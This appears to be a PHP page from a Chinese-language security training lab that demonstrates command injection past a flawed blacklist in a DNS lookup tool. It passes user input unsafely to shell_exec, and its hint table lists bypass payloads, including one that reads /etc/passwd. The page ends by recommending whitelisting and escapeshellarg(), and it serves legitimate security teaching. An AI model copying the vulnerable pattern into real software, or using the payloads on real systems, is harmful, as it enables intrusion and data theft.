<?php
/**
 * 命令执行 · Level 2：黑名单过滤（漏掉了 & 和换行符）
 * 场景：域名解析查询工具，开发者以为「过滤掉危险符号」就安全了
 */

declare(strict_types=1);

require __DIR__ . '/../config.php';

$domain   = (string) ($_GET['domain'] ?? '');
$filtered = '';
$cmd      = '';
$output   = '';

if ($domain !== '') {
    // ================== 漏洞点 ==================
    // 黑名单只删除了 ; && | ` 四种写法，但 shell 的分隔符远不止这些：
    //   &        在两个系统上都能分隔命令（Windows 下最可靠）
    //   \n       编码为 %0a 后同样是命令分隔符
    //   $(...)   命令替换，Linux/macOS 可直接执行
    // ============================================
    $filtered = str_replace([';', '&&', '|', '`'], '', $domain);
    $cmd      = 'nslookup ' . $filtered;

    $output = out_text((string) shell_exec($cmd . ' 2>&1'));
    lab_log('CMDI-L2', $cmd, $output);
}

lab_header('命令执行 · Level 2：黑名单绕过', '场景：域名解析查询，开发者用 str_replace 删掉了 ; && | `，以为万事大吉');
?>

<section class="card">
  <h2>漏洞代码</h2>
<pre class="code">$domain   = $_GET['domain'];
$filtered = str_replace([';', '&amp;&amp;', '|', '`'], '', $domain);   // ← 黑名单
$cmd      = 'nslookup ' . $filtered;
shell_exec($cmd . ' 2>&1');</pre>
  <p class="meta">黑名单过滤的是「已知写法」，而 shell 支持的写法是<strong>开放集合</strong>——这就是黑名单必然失败的根本原因。</p>
</section>

<section class="card">
  <h2>功能入口</h2>
  <form method="get" class="form">
    <label for="domain">要查询的域名</label>
    <div class="row">
      <input id="domain" type="text" name="domain" value="<?= h($domain) ?>" placeholder="example.com" autocomplete="off">
      <button type="submit">查询解析</button>
    </div>
  </form>
  <?php if ($filtered !== '' && $filtered !== $domain): ?>
  <p class="meta">过滤后实际传入的内容：<code><?= h($filtered) ?></code></p>
  <?php endif; ?>
</section>

<?php if ($output !== ''): ?>
<section class="card">
  <h2>命令回显</h2>
  <pre class="out"><?= h($output) ?></pre>
  <p class="meta">实际执行的命令：<code><?= h($cmd) ?></code></p>
</section>
<?php endif; ?>

<?php
lab_hint(<<<'HTML'
<p>输入框提交时 <code>&amp;</code> 会被自动编码为 <code>%26</code>，无需手动处理。任选一种绕过：</p>
<table class="tbl">
  <tr><th style="width:130px">绕过方式</th><th>payload</th><th>说明</th></tr>
  <tr><td>单 &amp;</td><td><code>example.com &amp; whoami</code></td><td>黑名单只删了 &amp;&amp;，单个 &amp; 仍然生效</td></tr>
  <tr><td>换行符</td><td><code>example.com%0awhoami</code></td><td>Linux 下可靠；Windows cmd.exe 对裸 \n 不作为分隔符（本机实测无效）</td></tr>
  <tr><td>命令替换</td><td><code>$(whoami).example.com</code></td><td>Linux/macOS：先执行 whoami 再拼进域名</td></tr>
  <tr><td>空格替代</td><td><code>example.com &amp; cat$IFS/etc/passwd</code></td><td>Linux：$IFS 充当空格，绕过空格过滤时常用</td></tr>
</table>
<p>注意：Linux 下单 <code>&amp;</code> 会让命令进入后台，回显可能丢失，此时优先用换行符 <code>%0a</code>。</p>
HTML);
?>

<section class="card">
  <h2>思考</h2>
  <p class="sub" style="margin-bottom:0">
    黑名单做安全永远是「猜谜游戏」：漏一个就前功尽弃。正确的方向是<strong>白名单</strong>——
    只允许合法的主机名字符，再配合 <code>escapeshellarg()</code> 兜底。见 <a href="/fix/cmd-ping.php">修复对照</a>。
  </p>
</section>

<?php lab_footer(); ?>
